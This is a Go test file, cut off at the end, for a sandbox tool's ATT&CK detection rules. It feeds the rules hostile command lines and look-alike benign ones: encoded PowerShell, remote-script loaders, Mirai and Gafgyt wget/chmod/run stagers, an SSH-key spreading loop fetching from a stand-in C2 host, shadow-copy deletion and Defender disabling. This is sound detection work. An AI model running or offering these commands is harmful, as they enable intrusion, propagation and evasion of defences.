package analysis

import (
	"encoding/json"
	"fmt"
	"strconv"
	"strings"
	"testing"

	"github.com/anubhavg-icpl/cherry/internal/session"
)

func ids(tags []Tag) string {
	var s []string
	for _, t := range tags {
		s = append(s, t.ID)
	}
	return strings.Join(s, ",")
}

func objOf(t *testing.T, js string) obj {
	t.Helper()
	o, ok := parseObj(json.RawMessage(js))
	if !ok {
		t.Fatalf("bad fixture %s", js)
	}
	return o
}

// Each rule fires on the behaviour it names, and the benign look-alikes an
// analyst sees in every run do NOT fire (a tag on normal activity would make
// every verdict "suspicious" and teach analysts to ignore it).
func TestAttackRulesTagTheBehaviourAndNotLookAlikes(t *testing.T) {
	cmd := func(c string) string { b, _ := json.Marshal(map[string]string{"CommandLine": c}); return string(b) }
	cases := []struct {
		name, kind, data, want string
	}{
		{"encoded powershell", "proc", cmd(`powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA`), "T1059.001,T1027"},
		{"plain powershell", "proc", cmd(`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -File x.ps1`), "T1059.001"},
		{"cmd /c", "proc", cmd(`C:\Windows\system32\cmd.exe /c echo hi`), "T1059.003"},
		{"sh -c", "proc", cmd(`/bin/sh -c id`), "T1059.004"},
		{"wscript", "proc", cmd(`wscript.exe C:\Users\a\Desktop\temp\inv.vbs`), "T1059.005"},
		{"mshta", "proc", cmd(`mshta.exe http://203.0.113.7/a.hta`), "T1218.005"},
		{"regsvr32 squiblydoo", "proc", cmd(`regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`), "T1218.010"},
		{"rundll32", "proc", cmd(`rundll32.exe C:\x.dll,Start`), "T1218.011"},
		{"rundll32 of a user-dir dll", "proc", cmd(`"C:\Windows\system32\rundll32.exe" C:\Users\a\AppData\Roaming\x.dll,DllMain`), "T1218.011"},
		{"rundll32 javascript", "proc", cmd(`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)`), "T1218.011"},
		{"rundll32 url.dll to a URL", "proc", cmd(`rundll32.exe url.dll,FileProtocolHandler http://203.0.113.7/a.hta`), "T1218.011"},
		{"windows' own pca task", "proc", cmd(`"C:\Windows\system32\rundll32.exe" C:\Windows\system32\PcaSvc.dll,PcaPatchSdbTask`), ""},
		{"windows dll by bare name", "proc", cmd(`rundll32.exe shell32.dll,Control_RunDLL`), ""},
		{"certutil download", "proc", cmd(`certutil -urlcache -split -f http://x/a.exe a.exe`), "T1140"},
		{"base64 decode", "proc", cmd(`sh -c echo aGk= | base64 -d`), "T1059.004,T1140"},
		{"schtasks create", "proc", cmd(`schtasks /create /tn upd /tr C:\x.exe /sc minute`), "T1053.005"},
		{"crontab", "proc", cmd(`crontab /tmp/c`), "T1053.003"},
		{"shadow copies", "proc", cmd(`vssadmin.exe Delete Shadows /All /Quiet`), "T1490"},
		{"bcdedit", "proc", cmd(`bcdedit /set {default} recoveryenabled No`), "T1490"},
		{"clear event log", "proc", cmd(`wevtutil.exe cl Security`), "T1685.005"},
		{"clear history", "proc", cmd(`bash -c history -c`), "T1059.004,T1070.003"},
		{"firewall off", "proc", cmd(`netsh advfirewall set allprofiles state off`), "T1686"},
		{"iptables flush", "proc", cmd(`iptables -F`), "T1686"},
		{"new local user", "proc", cmd(`net user backdoor P@ss /add`), "T1136.001"},
		{"useradd", "proc", cmd(`useradd -m sysd`), "T1136.001"},
		{"systeminfo", "proc", cmd(`systeminfo`), "T1082"},
		{"whoami", "proc", cmd(`whoami /all`), "T1033"},
		{"curl pipe sh", "proc", cmd(`curl -s http://x/i.sh | bash`), "T1105"},
		{"no command line uses name", "proc", `{"ProcessName":"mshta"}`, "T1218.005"},
		// look-alikes that must stay clean
		{"browser", "proc", cmd(`"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer`), ""},
		{"powershell in a path word", "proc", cmd(`C:\tools\powershellish\app.exe`), ""},
		{"short -e flag", "proc", cmd(`powershell -e x`), "T1059.001"},
		{"bash script, no -c", "proc", cmd(`/usr/bin/bash /home/a/build.sh`), ""},
		{"cron's own sysstat job", "proc", `{"CommandLine":"/bin/sh -c command -v debian-sa1 > /dev/null && debian-sa1 1 1","ParentProcessName":"cron"}`, ""},
		{"acpid power button", "proc", `{"CommandLine":"/bin/sh -c /etc/acpi/actions/hibinit-power.sh","ParentProcessName":"acpid"}`, ""},
		{"sample's own sh -c", "proc", `{"CommandLine":"/bin/sh -c id","ParentProcessName":"mirai"}`, "T1059.004"},
		{"curl without pipe", "proc", cmd(`curl -O http://x/readme.txt`), ""},
		// Linux loaders and stagers (#43; stager.go cites the basis of each rule)
		{"download, chmod, run", "proc", cmd(`sh -c cd /tmp; wget http://203.0.113.7/x.sh; chmod 777 x.sh; sh x.sh`), "T1059.004,T1105,T1222.002"},
		{"mirai loader's wget line", "proc", cmd(`/bin/busybox wget http://203.0.113.7:80/bins/mirai.arm -O - > dvrHelper; /bin/busybox chmod 777 dvrHelper; ./dvrHelper arm`), "T1105,T1222.002"},
		{"mirai loader's tftp line", "proc", cmd(`/bin/busybox tftp -g -l dvrHelper -r mirai.arm 203.0.113.7; /bin/busybox chmod 777 dvrHelper; ./upnp; ./dvrHelper 1.arm`), "T1105,T1222.002"},
		{"gafgyt's download over ssh (lab line)", "proc", cmd(`sh -c for k in /root/.ssh/id_rsa /root/.ssh/id_ed25519 /root/.ssh/id_dsa /root/.ssh/id_ecdsa; do [ -f "$k" ] || continue; for h in $(grep -oE '^[^ ,]+' /root/.ssh/known_hosts 2>/dev/null | grep -v '^|' | head -25); do ssh -i "$k" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=6 -o BatchMode=yes root@"$h" 'wget -q -T 15 http://c2.example.test/l.sh -O /tmp/.s 2>/dev/null && sh /tmp/.s ssh-spread' 2>/dev/null & done; done`), "T1059.004,T1105"},
		{"sh -c with the fetch first", "proc", cmd(`sh -c wget http://203.0.113.7/a -O a && sh a`), "T1059.004,T1105"},
		{"sudo, nohup and an assignment wrap the commands", "proc", cmd(`X=1 sudo -u root wget -q http://203.0.113.7/a -O a; chmod +x a; nohup ./a &`), "T1105,T1222.002"},
		{"retry loop until the download works", "proc", cmd(`until wget -q http://203.0.113.7/a -O a; do sleep 1; done; chmod +x a; ./a`), "T1105,T1222.002"},
		{"download in an if", "proc", cmd(`if wget -q http://203.0.113.7/a -O a; then chmod +x a; ./a; fi`), "T1105,T1222.002"},
		{"curl -o, chmod, run in the background", "proc", cmd(`curl -fsSLo /tmp/.x http://203.0.113.7/a && chmod +x /tmp/.x && /tmp/.x &`), "T1105,T1222.002"},
		{"download with its output discarded", "proc", cmd(`wget -q http://203.0.113.7/a -O a >/dev/null 2>&1; chmod +x a; ./a`), "T1105,T1222.002"},
		{"curl -O then sh, no chmod", "proc", cmd(`curl -O http://203.0.113.7/a.sh && sh a.sh`), "T1105"},
		{"ftpget, chmod, run", "proc", cmd(`ftpget -u u -p p 203.0.113.7 x x; chmod +x x; ./x`), "T1105,T1222.002"},
		{"chmod by glob", "proc", cmd(`wget http://203.0.113.7/a; chmod +x *; ./a`), "T1105,T1222.002"},
		{"a glob does not reach a dotfile", "proc", cmd(`wget http://203.0.113.7/a -O .a; chmod +x *; ./.a`), "T1105"},
		{"url with an & before the -o", "proc", cmd(`curl http://203.0.113.7/?a=1&b=2 -o a.sh; sh a.sh`), "T1105"},
		{"apostrophe the argv join left open", "proc", cmd(`sh -c echo it's; wget http://203.0.113.7/a -O a; chmod +x a; ./a`), "T1059.004,T1105,T1222.002"},
		{"chmod that adds no exec bit", "proc", cmd(`wget http://203.0.113.7/a.sh; chmod 644 a.sh; sh a.sh`), "T1105"},
		{"chmod of another file", "proc", cmd(`wget http://203.0.113.7/a -O a; chmod +x other; sh a`), "T1105"},
		{"pipe and chain on one line tag T1105 once", "proc", cmd(`wget http://203.0.113.7/a -O a; sh a; wget -qO- http://203.0.113.7/i | sh`), "T1105"},
		{"download piped into sudo bash", "proc", cmd(`wget -qO- http://203.0.113.7/i.sh | sudo -E bash`), "T1105"},
		{"download piped into busybox sh", "proc", cmd(`busybox wget -qO- http://203.0.113.7/i.sh | busybox sh`), "T1105"},
		{"download piped into /bin/sh", "proc", cmd(`curl -s http://203.0.113.7/i.sh | /bin/sh`), "T1105"},
		// look-alikes of the loader rules: builds, installs, package managers
		{"build from a downloaded tarball", "proc", cmd(`sh -c wget https://example.org/src.tar.gz && tar xzf src.tar.gz && cd src && ./configure && make`), "T1059.004"},
		{"download, chmod and install, never run", "proc", cmd(`curl -LO https://example.org/kubectl && chmod +x kubectl && mv kubectl /usr/local/bin/`), ""},
		{"a user's curl -fsSL -o, not run", "proc", cmd(`curl -fsSL https://example.org/get.sh -o get.sh`), ""},
		{"download handed to dpkg", "proc", cmd(`wget http://203.0.113.7/p.deb && dpkg -i p.deb`), ""},
		{"download, then another file is run", "proc", cmd(`wget http://203.0.113.7/readme.txt; ./configure`), ""},
		{"echo only mentions wget", "proc", cmd(`echo wget http://203.0.113.7/a -O a; ./a`), ""},
		{"apt installs the tools", "proc", cmd(`apt-get install -y wget curl`), ""},
		{"apt's http method", "proc", cmd(`/usr/lib/apt/methods/http`), ""},
		{"update-notifier's downloader", "proc", cmd(`/usr/bin/python3 /usr/lib/update-notifier/package-data-downloader`), ""},
		{"snap install", "proc", cmd(`snap install curl`), ""},
		// a staging-dir process under another name (lab: gafgyt 1b9832cd...)
		{"gafgyt's copy as dbus-daemon", "proc", `{"ProcessName":"dbus-daemon","Id":838,"Path":"/var/tmp/.kestrelw","ParentProcessName":"systemd","CommandLine":".kestrelw kestrel --g"}`, "T1036.005"},
		{"gafgyt's copy as uhttpd", "proc", `{"ProcessName":"uhttpd","Id":871,"Path":"/var/tmp/.kestrelw","ParentProcessName":"systemd"}`, "T1036.005"},
		{"self-deleted sample under a random name", "proc", `{"ProcessName":"xkqjdhsa","Path":"/dev/shm/mirai (deleted)","CommandLine":"dvrHelper"}`, "T1036.005"},
		{"gafgyt's copy under its own name", "proc", `{"ProcessName":".kestrelw","Id":838,"Path":"/var/tmp/.kestrelw","CommandLine":".kestrelw kestrel --g"}`, ""},
		{"record without a process name", "proc", `{"Path":"/tmp/tool","CommandLine":"/tmp/tool"}`, ""},
		{"self-deleted sample under its own name", "proc", `{"ProcessName":"mirai","Path":"/tmp/mirai (deleted)"}`, ""},
		{"name cut to the kernel's 15 bytes", "proc", `{"ProcessName":"averylongsample","Path":"/tmp/averylongsamplename.bin"}`, ""},
		{"agent drops .exe from the name", "proc", `{"ProcessName":"tool","Path":"/tmp/tool.exe"}`, ""},
		{"appimage's AppRun", "proc", `{"ProcessName":"AppRun","Path":"/tmp/.mount_foo1a2b3c/usr/bin/foo"}`, ""},
		{"rename in the sample's own folder is not a staging dir", "proc", `{"ProcessName":"odhcpd","Id":836,"Path":"/home/ubuntu/Desktop/temp/gafgyt","CommandLine":"/home/ubuntu/Desktop/temp/gafgyt"}`, ""},
		{"installed program, name differs", "proc", `{"ProcessName":"foo.py","Path":"/usr/bin/python3.12","CommandLine":"/usr/bin/python3 /usr/lib/foo.py"}`, ""},
		// lab runs (attack.go cites the samples)
		{"defender exclusion of the sample", "proc", cmd(`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" Add-MpPreference -ExclusionPath "C:\Users\a\Desktop\temp\x.exe"`), "T1059.001,T1685"},
		{"defender realtime off", "proc", cmd(`powershell Set-MpPreference -DisableRealtimeMonitoring $true`), "T1059.001,T1685"},
		{"defender exclusion removed", "proc", cmd(`powershell Remove-MpPreference -ExclusionPath C:\build`), "T1059.001"},
		{"defender tuned, not weakened", "proc", cmd(`powershell Set-MpPreference -SignatureUpdateInterval 1`), "T1059.001"},
		{"sample re-starts itself bare", "proc", `{"ProcessName":"asyncrat","ParentProcessName":"asyncrat","ParentProcessId":5472,"CommandLine":"\"C:\\Users\\a\\Desktop\\temp\\asyncrat.exe\" "}`, "T1055.012"},
		{"edge setup re-starts itself", "proc", `{"ProcessName":"setup","ParentProcessName":"setup","CommandLine":"\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\157.0\\Installer\\setup.exe\""}`, ""},
		{"electron child of the same name", "proc", `{"ProcessName":"Code","ParentProcessName":"Code","CommandLine":"\"C:\\Users\\a\\AppData\\Local\\Programs\\VS Code\\Code.exe\" --type=renderer"}`, ""},
		{"same name, no command line reported", "proc", `{"ProcessName":"x","ParentProcessName":"x","Path":"C:\\Users\\a\\x.exe"}`, ""},
		{"sample started by explorer", "proc", `{"ProcessName":"x","ParentProcessName":"explorer","CommandLine":"\"C:\\Users\\a\\Desktop\\temp\\x.exe\" "}`, ""},

		{"run key", "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","Name":"upd","Value":"C:\\x.exe"}`, "T1547.001"},
		{"runonce", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce","Name":"a","Value":"b"}`, "T1547.001"},
		{"service", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\evilsvc","Name":"ImagePath","Value":"C:\\x.exe"}`, "T1543.003"},
		{"winlogon", "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon","Name":"Shell","Value":"explorer.exe,x.exe"}`, "T1547.004"},
		{"appinit", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows","Name":"AppInit_DLLs","Value":"x.dll"}`, "T1546.010"},
		{"other value under Windows key", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows","Name":"Spooler","Value":"yes"}`, ""},
		{"cron.d", "reg", `{"PSPath":"/etc/cron.d/","Name":"upd","Value":"* * * * * root x"}`, "T1053.003"},
		{"user crontab", "reg", `{"PSPath":"/var/spool/cron/crontabs/","Name":"root","Value":"x"}`, "T1053.003"},
		{"systemd unit", "reg", `{"PSPath":"/etc/systemd/system/","Name":"x.service","Value":"[Service]"}`, "T1543.002"},
		{"user systemd", "reg", `{"PSPath":"/home/a/.config/systemd/user/","Name":"x.service","Value":"y"}`, "T1543.002"},
		{"bashrc", "reg", `{"PSPath":"/home/a/","Name":".bashrc","Value":"x"}`, "T1546.004"},
		{"profile.d", "reg", `{"PSPath":"/etc/profile.d/","Name":"x.sh","Value":"x"}`, "T1546.004"},
		{"xdg autostart", "reg", `{"PSPath":"/home/a/.config/autostart/","Name":"x.desktop","Value":"x"}`, "T1547.013"},
		{"ld.so.preload", "reg", `{"PSPath":"/etc/","Name":"ld.so.preload","Value":"/tmp/x.so"}`, "T1574.006"},
		{"authorized_keys", "reg", `{"PSPath":"/root/.ssh/","Name":"authorized_keys","Value":"ssh-ed25519 AAAA"}`, "T1098.004"},
		{"sudoers.d", "reg", `{"PSPath":"/etc/sudoers.d/","Name":"x","Value":"ALL"}`, "T1548.003"},
		{"udev", "reg", `{"PSPath":"/etc/udev/rules.d/","Name":"99-x.rules","Value":"RUN+="}`, "T1546.017"},
		{"apt hook", "reg", `{"PSPath":"/etc/apt/apt.conf.d/","Name":"99x","Value":"APT::Update::Pre-Invoke"}`, "T1546.016"},
		{"rc.local", "reg", `{"PSPath":"/etc/","Name":"rc.local","Value":"x"}`, "T1037.004"},

		{"odd port", "net", `{"RemoteAddress":"203.0.113.7","RemotePort":4444}`, "T1571"},
		{"https", "net", `{"RemoteAddress":"203.0.113.7","RemotePort":443}`, ""},
		{"exe download", "httpdump", `{"Url":"http://203.0.113.7/payload.exe","Method":"GET"}`, "T1105"},
		{"script with query", "httpdump", `{"Url":"http://x/a.ps1?v=2"}`, "T1105"},
		{"web page", "httpdump", `{"Url":"https://example.com/index.html"}`, ""},
		{"exe in a path segment only", "httpdump", `{"Url":"https://x/setup.exe/readme"}`, ""},
		{"vidar steam dead drop", "httpdump", `{"Url":"https://steamcommunity.com/profiles/76561198595137506/gate","Method":"POST","Headers":{"User-Agent":"Mozilla/5.0"}}`, "T1102.001"},
		{"vidar telegram dead drop", "httpdump", `{"Url":"https://telegram.me/n13zdne/gate","Method":"POST","Headers":{"User-Agent":"Mozilla/5.0"}}`, "T1102.001"},
		{"steam store page", "httpdump", `{"Url":"https://store.steampowered.com/app/570","Method":"GET","Headers":{"User-Agent":"Mozilla/5.0"}}`, ""},
		{"telegram home", "httpdump", `{"Url":"https://telegram.org/","Method":"GET","Headers":{"User-Agent":"Mozilla/5.0"}}`, ""},
		{"request without user-agent", "httpdump", `{"Url":"http://c2.example.test/","Method":"GET","Headers":{"Connection":"Keep-Alive","Host":"c2.example.test"}}`, "T1071.001"},
		{"browser request", "httpdump", `{"Url":"http://www.msftconnecttest.com/redirect","Method":"GET","Headers":{"Host":"www.msftconnecttest.com","user-agent":"Mozilla/5.0"}}`, ""},
		{"empty headers", "httpdump", `{"Url":"http://x/","Headers":{}}`, ""},
		// bot beacon (#43): the template of the lab's mirai loader, GET /?a=%s&h=%s&t=%s&p=%d
		{"beacon: bare ip, letter parameters", "httpdump", `{"Url":"http://203.0.113.7/?a=bot&h=ubuntu&t=1700000000&p=80","Method":"GET","Headers":{"User-Agent":"Mozilla/4.0"}}`, "T1071"},
		{"beacon without a user-agent also trips that rule", "httpdump", `{"Url":"http://203.0.113.7/?a=bot&h=ubuntu&t=1700000000&p=80","Method":"GET","Headers":{"Host":"203.0.113.7"}}`, "T1071.001,T1071"},
		{"beacon url opened in a browser", "httpdump", `{"Url":"http://203.0.113.7/?a=1&b=2&c=3","Method":"GET","Headers":{"User-Agent":"Mozilla/5.0","Accept-Language":"en-US,en;q=0.9"}}`, ""},
		{"beacon shape to a host name", "httpdump", `{"Url":"http://c2.example.test/?a=1&b=2&c=3","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"two letter parameters only", "httpdump", `{"Url":"http://203.0.113.7/?a=1&b=2","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"parameter names of several letters", "httpdump", `{"Url":"http://203.0.113.7/?id=1&name=x&type=y","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"one letter parameter repeated", "httpdump", `{"Url":"http://203.0.113.7/?a=1&a=2&a=3","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"letter parameters on a path", "httpdump", `{"Url":"http://203.0.113.7/gate.php?a=1&b=2&c=3","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"beacon shape as a POST", "httpdump", `{"Url":"http://203.0.113.7/?a=1&b=2&c=3","Method":"POST","Headers":{"User-Agent":"x"}}`, ""},
		{"letter parameters carrying a payload", "httpdump", `{"Url":"http://203.0.113.7/?a=` + strings.Repeat("A", 65) + `&b=2&c=3","Method":"GET","Headers":{"User-Agent":"x"}}`, ""},
		{"apt's archive request by ip", "httpdump", `{"Url":"http://203.0.113.7/ubuntu/dists/noble/InRelease","Method":"GET","Headers":{"User-Agent":"Debian APT-HTTP/1.3 (2.8.3)"}}`, ""},
		{"snapd's store call (lab)", "httpdump", `{"Url":"https://api.snapcraft.io/api/v1/snaps/auth/request-id","Method":"POST","Headers":{"User-Agent":"snapd/2.78+ubuntu24.04 (series 16; classic)"}}`, ""},
		{"startup folder file", "file", `{"Action":"created","Path":"C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"}`, "T1547.001"},
		{"task file", "file", `{"Action":"created","Path":"C:\\Windows\\System32\\Tasks\\upd"}`, "T1053.005"},
		{"linux unit file", "file", `{"Action":"modified","Path":"/etc/systemd/system/x.service"}`, "T1543.002"},
		{"deleted startup file", "file", `{"Action":"deleted","Path":"C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"}`, ""},
		{"ordinary drop", "file", `{"Action":"created","Path":"C:\\Users\\a\\AppData\\Local\\Temp\\x.tmp"}`, ""},
		{"txt lookup", "dns", `{"Name":"cmd.evil.test","Type":"TXT"}`, "T1071.004"},
		{"tunnel label", "dns", `{"Name":"` + strings.Repeat("a", 45) + `.evil.test","Type":"A"}`, "T1071.004"},
		{"normal lookup", "dns", `{"Name":"www.example.com","Type":"A"}`, ""},
	}
	for _, c := range cases {
		tags := tagsFor(c.kind, objOf(t, c.data))
		if got := ids(tags); got != c.want {
			t.Errorf("%s: tags %q, want %q", c.name, got, c.want)
		}
		for _, tg := range tags {
			if tg.Name == "" || tg.Why == "" {
				t.Errorf("%s: tag %+v lacks a name or evidence", c.name, tg)
			}
		}
	}
}

// Verdict levels follow the score thresholds; a technique counts once no
// matter how many cards show it; reasons list the heaviest first.
func TestVerdictScoresDistinctTechniquesHeaviestFirst(t *testing.T) {
	card := func(tags ...Tag) Card { return Card{Tags: tags} }
	if v := verdictOf(); v.Level != "none" || v.Score != 0 || v.Reasons == nil {
		t.Fatalf("empty: %+v", v)
	}
	ps := tPowerShell.tag("a")
	if v := verdictOf([]Card{card(ps), card(ps), card(ps)}); v.Level != "none" || v.Score != 1 {
		t.Fatalf("one light technique repeated: %+v", v)
	}
	if v := verdictOf([]Card{card(ps)}, []Card{card(tNonStdPort.tag("b"))}); v.Level != "suspicious" || v.Score != 3 {
		t.Fatalf("suspicious: %+v", v)
	}
	v := verdictOf([]Card{card(ps)}, []Card{card(tRunKey.tag("Run = x.exe"))}, []Card{card(tInhibit.tag("vssadmin"))})
	if v.Level != "malicious" || v.Score != 9 || len(v.Reasons) != 3 ||
		!strings.HasPrefix(v.Reasons[0], "T1490 Inhibit System Recovery: vssadmin") || !strings.HasPrefix(v.Reasons[2], "T1059.001") {
		t.Fatalf("malicious: %+v", v)
	}
}

// End to end through Build: a dropper session gets tagged cards and a
// malicious verdict with its reasons; the replay cut-off before the
// persistence step lowers it, so the verdict follows the slider.
func TestBuildTagsCardsAndVerdictFollowsReplay(t *testing.T) {
	evs := []session.Event{
		ev(1000, "proc", `{"ProcessName":"powershell","Id":7,"CommandLine":"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"}`),
		ev(5000, "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","Name":"upd","Value":"C:\\x.exe"}`),
	}
	full := enricher(t).Build(evs, 0)
	if ids(full.Proc[0].Tags) != "T1059.001,T1027" || ids(full.Reg[0].Tags) != "T1547.001" {
		t.Fatalf("tags: %+v %+v", full.Proc[0].Tags, full.Reg[0].Tags)
	}
	if full.Verdict.Level != "malicious" || full.Verdict.Score != 7 {
		t.Fatalf("full verdict: %+v", full.Verdict)
	}
	early := enricher(t).Build(evs, 2000)
	if early.Verdict.Level != "suspicious" || early.Verdict.Score != 4 {
		t.Fatalf("verdict before the Run key: %+v", early.Verdict)
	}
	b, _ := json.Marshal(enricher(t).Build([]session.Event{ev(1, "net", `{"RemoteAddress":"8.8.8.8","RemotePort":443}`)}, 0))
	if !strings.Contains(string(b), `"tags":[]`) || !strings.Contains(string(b), `"reasons":[]`) {
		t.Fatalf("tags/reasons must be [] not null for the UI: %s", b)
	}
}

// Vidar's dead-drop POSTs alone make a run malicious; a person merely
// opening a Steam profile stays suspicious.
func TestDeadDropPostIsMaliciousButAProfileVisitIsNot(t *testing.T) {
	card := func(method, url string) Card {
		o, _ := parseObj(json.RawMessage(`{"Url":"` + url + `","Method":"` + method + `","Headers":{"User-Agent":"Mozilla/5.0"}}`))
		return Card{Tags: tagsFor("httpdump", o)}
	}
	post := verdictOf([]Card{card("POST", "https://steamcommunity.com/profiles/76561198595137506/gate")})
	get := verdictOf([]Card{card("GET", "https://steamcommunity.com/id/gaben")})
	if post.Level != "malicious" || get.Level != "suspicious" {
		t.Fatalf("POST %s %d, GET %s %d: want malicious, suspicious", post.Level, post.Score, get.Level, get.Score)
	}
}

// The lab's Mirai loader (800332942b91..., #43) started from Desktop/temp,
// opened one connection to a non-standard port and scored suspicious 2: its
// beacon template was only in its memory. The request in this replay is
// SYNTHETIC, made from that template (the lab run was offline: no request
// was ever seen). Seen, it makes the run malicious; the replay position
// before it gives the lab's result back.
func TestMiraiLoaderBecomesMaliciousOnceItsBeaconIsSeen(t *testing.T) {
	evs := []session.Event{
		ev(1000, "proc", `{"ProcessName":"mirai","Id":828,"Path":"/home/ubuntu/Desktop/temp/mirai","ParentProcessName":"cherry-agent","CommandLine":"/home/ubuntu/Desktop/temp/mirai"}`),
		ev(2000, "net", `{"LocalAddress":"192.168.122.50","LocalPort":40000,"RemoteAddress":"203.0.113.7","RemotePort":18084,"State":"SynSent","Protocol":"tcp","OwningProcess":828,"OwningProcessName":"mirai"}`),
		ev(5000, "httpdump", `{"Url":"http://203.0.113.7/?a=bot&h=ubuntu&t=1700000000&p=80","Method":"GET","Headers":{"Host":"203.0.113.7","User-Agent":"Mozilla/4.0"}}`),
	}
	seen := enricher(t).Build(evs, 0)
	if seen.Verdict.Level != "malicious" || seen.Verdict.Score != 5 || ids(seen.HTTP[0].Tags) != "T1071" {
		t.Fatalf("beacon seen: %+v, http tags %q", seen.Verdict, ids(seen.HTTP[0].Tags))
	}
	lab := enricher(t).Build(evs, 3000)
	if lab.Verdict.Level != "suspicious" || lab.Verdict.Score != 2 || len(lab.Verdict.Reasons) != 1 || !strings.HasPrefix(lab.Verdict.Reasons[0], "T1571") {
		t.Fatalf("before the beacon: %+v", lab.Verdict)
	}
}

// One sign of a loader is suspicious, two are malicious: the weights of the
// loader rules are what moves a verdict, so they are pinned by the levels
// they make together with the T1571 connection and with each other.
func TestLoaderRulesScoreOneSignSuspiciousAndTwoMalicious(t *testing.T) {
	const (
		rename = `{"ProcessName":"dbus-daemon","Path":"/var/tmp/.kestrelw","CommandLine":".kestrelw kestrel --g"}`
		odd    = `{"RemoteAddress":"203.0.113.7","RemotePort":18084}`
		beacon = `{"Url":"http://203.0.113.7/?a=bot&h=ubuntu&t=1&p=80","Method":"GET","Headers":{"User-Agent":"Mozilla/4.0"}}`
		run    = `{"CommandLine":"sh -c wget http://203.0.113.7/a -O /tmp/a; sh /tmp/a"}`
		chmod  = `{"CommandLine":"sh -c wget http://203.0.113.7/a -O /tmp/a; chmod +x /tmp/a; /tmp/a"}`
	)
	type sign struct{ kind, data string }
	cases := []struct {
		name  string
		evs   []sign
		level string
		score int
	}{
		{"renamed staging-dir copy", []sign{{"proc", rename}}, "suspicious", 3},
		{"renamed staging-dir copy that connects out", []sign{{"proc", rename}, {"net", odd}}, "malicious", 5},
		{"beacon", []sign{{"httpdump", beacon}}, "suspicious", 3},
		{"beacon and an odd-port connection", []sign{{"httpdump", beacon}, {"net", odd}}, "malicious", 5},
		{"download, then run", []sign{{"proc", run}}, "suspicious", 3},
		{"download, chmod, run", []sign{{"proc", chmod}}, "malicious", 6},
	}
	for _, c := range cases {
		var cards []Card
		for _, e := range c.evs {
			cards = append(cards, Card{Tags: tagsFor(e.kind, objOf(t, e.data))})
		}
		if v := verdictOf(cards); v.Level != c.level || v.Score != c.score {
			t.Errorf("%s: %s %d, want %s %d (%v)", c.name, v.Level, v.Score, c.level, c.score, v.Reasons)
		}
	}
}

// A command line is guest data, so cmdchain.go reads a bounded part of it (its
// GUARD): what lies past a bound is not read. Each pair puts the same stager
// on the last step inside a bound (tagged T1105) and one step past it (not),
// so a bound that is removed, or off by one, fails here and not in production
// on a line a hostile sample chose. The sizes come from the constants: the
// pairs pin the logic of each bound, not its number.
func TestStagerReaderStopsAtItsBounds(t *testing.T) {
	const stager = `wget http://203.0.113.7/a -O a; ./a`
	name := func(n int) string { return strings.Repeat("a", n) }
	nest := func(levels int, s string) string { // levels of sh -c '...' around s
		for i := 0; i < levels; i++ {
			s = "sh -c '" + strings.ReplaceAll(s, "'", `'\''`) + "'"
		}
		return s
	}
	downloads := func(n int) string { // n downloads; the last one is run
		var b strings.Builder
		for i := 1; i <= n; i++ {
			fmt.Fprintf(&b, "wget http://203.0.113.7/f%d -O f%d; ", i, i)
		}
		return b.String() + "./f" + strconv.Itoa(n)
	}
	globs := func(misses int) string { // globs that match nothing, then one that does
		return "wget http://203.0.113.7/a -O a; " + strings.Repeat("./z*; ", misses) + "./a*"
	}
	cases := []struct {
		name string
		line string
		tag  string // the tag looked for: T1105 when empty
		want bool   // tagged
	}{
		{"stager ending at the last scanned byte", strings.Repeat(" ", chainScanMax-len(stager)) + stager, "", true},
		{"stager one byte past the scanned prefix", strings.Repeat(" ", chainScanMax-len(stager)+1) + stager, "", false},
		{"commands up to the command budget", strings.Repeat("true; ", chainCmdMax-2) + stager, "", true},
		{"one command past the budget", strings.Repeat("true; ", chainCmdMax-1) + stager, "", false},
		{"scripts carried to the depth limit", nest(chainDepthMax, stager), "", true},
		{"a script carried one level deeper", nest(chainDepthMax+1, stager), "", false},
		{"downloads up to the tracked limit", downloads(chainFilesMax), "", true},
		{"one download past the limit", downloads(chainFilesMax + 1), "", false},
		{"chmod files up to the limit", stager + "; chmod +x " + strings.Repeat("z ", chainFilesMax-1) + "a", "T1222.002", true},
		{"one chmod file past the limit", stager + "; chmod +x " + strings.Repeat("z ", chainFilesMax) + "a", "T1222.002", false},
		{"glob words up to the match budget", globs(chainGlobMax - 1), "", true},
		{"one glob word past the budget", globs(chainGlobMax), "", false},
		{"glob and name of the matcher's size", "wget http://203.0.113.7/a -O " + name(globMax) + "; ./" + name(globMax-1) + "*", "", true},
		{"glob one byte past the matcher's size", "wget http://203.0.113.7/a -O " + name(globMax) + "; ./" + name(globMax) + "*", "", false},
		{"name one byte past the matcher's size", "wget http://203.0.113.7/a -O " + name(globMax+1) + "; ./a*", "", false},
